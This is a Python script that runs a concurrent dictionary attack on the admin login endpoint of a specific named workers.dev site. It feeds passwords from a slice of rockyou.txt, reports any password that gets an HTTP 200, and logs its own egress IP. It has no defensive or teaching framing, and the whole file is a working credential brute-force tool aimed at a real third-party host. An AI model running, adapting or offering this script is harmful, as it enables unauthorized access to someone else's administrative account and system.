import asyncio, aiohttp, sys, time, os
from aiohttp_socks import ProxyConnector
B='https://cergif-skins.studentiknn.workers.dev'
EP='/api/admin/login'
H={'User-Agent':'Mozilla/5.0','Connection':'close'}
start=int(sys.argv[1]); count=int(sys.argv[2])
import requests
try:
    ip=requests.get('https://api.ipify.org',timeout=10).text
except Exception: ip='?'
print('egress ip',ip,flush=True)

def cands():
    out=[]
    fn='rockyou.txt'
    if os.path.exists(fn):
        with open(fn,'rb') as f:
            for i,line in enumerate(f):
                if i<start+count and i>=start:
                    out.append(line.decode('utf-8','ignore').strip())
    return out
q=cands()
print('cands',len(q),flush=True)
qi=0; lock=asyncio.Lock(); found=[]
async def hit(s,pw):
    try:
        async with s.post(B+EP,json={'password':pw},timeout=12,headers=H) as r:
            return r.status,(await r.text())[:200]
    except Exception as e: return 0,type(e).__name__
async def runner():
    global qi
    s=aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=60,ttl_dns_cache=600))
    wend=time.time()+190
    while True:
        b=[]
        async with lock:
            for _ in range(8):
                if qi<len(q): b.append(q[qi]); qi+=1
        if not b: break
        res=await asyncio.gather(*[hit(s,pw) for pw in b])
        for pw,(c,t) in zip(b,res):
            if c==200:
                print('*** FOUND',repr(pw),t,flush=True)
                found.append(pw)
        await asyncio.sleep(max(0.2,wend-time.time()))
    await s.close()
async def main():
    await asyncio.gather(*[runner() for _ in range(6)])
    print('done',qi,'found',found,flush=True)
asyncio.run(main())
